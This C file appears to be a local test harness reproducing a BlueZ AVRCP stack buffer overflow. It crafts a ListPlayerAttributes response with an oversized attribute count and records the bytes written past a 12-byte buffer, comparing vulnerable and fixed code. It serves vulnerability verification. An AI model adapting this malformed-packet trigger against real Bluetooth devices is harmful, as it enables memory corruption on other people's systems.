/* Local harness for BlueZ CVE-2026-85218 / GHSA-m2vx-pw5f-rc8v.
 * Only the two pinned avrcp.c functions and the util_iov helpers are upstream;
 * everything below this comment is a loopback-free, file-only shim: it builds
 * an AVRCP ListPlayerAttributes response exactly as the peer would put it on
 * the wire and captures the outbound GetCurrentPlayerValue request. */
#include <errno.h>
#include <inttypes.h>
#include <stdarg.h>
#include <stdbool.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/uio.h>

typedef int gboolean;
#define FALSE 0
#define TRUE 1
#define MIN(a, b) ((a) < (b) ? (a) : (b))

#define AVRCP_ATTRIBUTE_ILEGAL	0x00
#define AVRCP_ATTRIBUTE_ILLEGAL	0x00
#define AVRCP_ATTRIBUTE_LAST	4
#define AVRCP_HEADER_LENGTH	7
#define IEEEID_BTSIG		0x001958
#define AVRCP_PACKET_TYPE_SINGLE	0x00
#define AVRCP_LIST_PLAYER_ATTRIBUTES	0x11
#define AVRCP_GET_CURRENT_PLAYER_VALUE	0x13
#define AVC_CTYPE_STATUS	0x1
#define AVC_SUBUNIT_PANEL	0x09
#define AVC_CTYPE_REJECTED	0x0a
#define AVC_CTYPE_NOT_IMPLEMENTED 0x08

struct avrcp_header {
	uint8_t company_id[3];
	uint8_t pdu_id;
	uint8_t packet_type:2;
	uint8_t rsvd:6;
	uint16_t params_len;
	uint8_t params[0];
} __attribute__ ((packed));
void *util_iov_pull(struct iovec *iov, size_t len);
void *util_iov_pull_mem(struct iovec *iov, size_t len);
void *util_iov_pull_u8(struct iovec *iov, uint8_t *val);

struct avctp { int dummy; };
struct avrcp { struct avctp *conn; };
static void avrcp_player_value_rsp(void) { }

static uint16_t cpu_to_be16(uint16_t v) { return (v << 8) | (v >> 8); }
static uint16_t be16_to_cpu(uint16_t v) { return cpu_to_be16(v); }
static void set_company_id(uint8_t *dst, uint16_t id)
{
	dst[0] = id >> 16;
	dst[1] = id >> 8;
	dst[2] = id;
}

static int error(const char *fmt, ...)
{
	va_list ap;
	va_start(ap, fmt);
	printf("ERROR ");
	vprintf(fmt, ap);
	printf("\n");
	va_end(ap);
	return -1;
}

/* Captured outbound request; the caller's 12-byte stack buf is copied here
 * verbatim, so offsets >= 12 are the bytes written past it. */
static uint8_t captured[512];
static size_t captured_len;
static size_t captured_count_byte;

static void avctp_send_vendordep_req(struct avctp *conn, uint8_t ctype,
					uint8_t subunit, const void *buf,
					size_t len, void (*cb)(void), void *ud)
{
	(void) conn; (void) ctype; (void) subunit; (void) cb; (void) ud;
	captured_len = len < sizeof(captured) ? len : sizeof(captured);
	memcpy(captured, buf, captured_len);
	captured_count_byte = captured[7];
	printf("CAPTURED len=%zu params0=0x%02x params_len=%u\n",
			len, captured[7], be16_to_cpu(
				*(uint16_t *) (const void *) ((const uint8_t *) buf + 5)));
	printf("CAPTURED_BYTES params1_4=");
	for (size_t i = 8; i < 12; i++)
		printf("%02x", captured[i]);
	printf(" oob_12_19=");
	for (size_t i = 12; i < 20; i++)
		printf("%02x", captured[i]);
	printf(" oob_260_263=");
	for (size_t i = 260; i < 264 && i < captured_len; i++)
		printf("%02x", captured[i]);
	printf("\n");
}

#ifdef FIXED_SLICE
#include "slice_fixed.inc"
#else
#include "slice_vuln.inc"
#endif
#include "util_iov.inc"

static uint8_t operands[512];
static struct avrcp session = { .conn = &(struct avctp) { 0 } };

/* Peer response: 7-byte AVRCP header, one count byte, then declared_len
 * attribute bytes. Valid IDs are 1..4 repeated, the filter accepts all. */
static size_t build_response(size_t declared_len, bool invalid_bytes)
{
	struct avrcp_header *pdu = (void *) operands;

	memset(operands, 0, sizeof(operands));
	set_company_id(pdu->company_id, IEEEID_BTSIG);
	pdu->pdu_id = AVRCP_LIST_PLAYER_ATTRIBUTES;
	pdu->packet_type = AVRCP_PACKET_TYPE_SINGLE;
	pdu->params_len = cpu_to_be16(1 + declared_len);
	pdu->params[0] = declared_len;
	for (size_t i = 0; i < declared_len; i++)
		pdu->params[1 + i] = invalid_bytes ? 0x05 : (uint8_t) (1 + i % 4);
	return AVRCP_HEADER_LENGTH + 1 + declared_len;
}

int main(int argc, char **argv)
{
	const char *mode = argc > 1 ? argv[1] : "safe";
	setvbuf(stdout, NULL, _IONBF, 0);
	size_t declared = argc > 2 ? (size_t) strtoul(argv[2], NULL, 0) : 4;

	if (!strcmp(mode, "rsp") || !strcmp(mode, "safe") ||
			!strcmp(mode, "invalid")) {
		size_t n = build_response(declared, !strcmp(mode, "invalid"));
		printf("MODE %s declared=%zu operand_count=%zu\n", mode, declared, n);
		avrcp_list_player_attributes_rsp(session.conn, AVC_CTYPE_STATUS,
						0, 0, operands, n, &session);
		printf("PARSER_RETURNED\n");
	} else if (!strcmp(mode, "sink2")) {
		uint8_t attrs[255];
		for (size_t i = 0; i < sizeof(attrs); i++)
			attrs[i] = (uint8_t) (1 + i % 4);
		printf("MODE sink2 count=255\n");
		avrcp_get_current_player_value(&session, attrs, 255);
		printf("SINK_RETURNED\n");
	} else {
		fprintf(stderr, "usage: %s rsp|safe|invalid|sink2 [count]\n", argv[0]);
		return 2;
	}
	printf("CAPTURED_COUNT_BYTE=0x%02lx CAPTURED_LEN=%zu\n",
			captured_count_byte, captured_len);
	return 0;
}
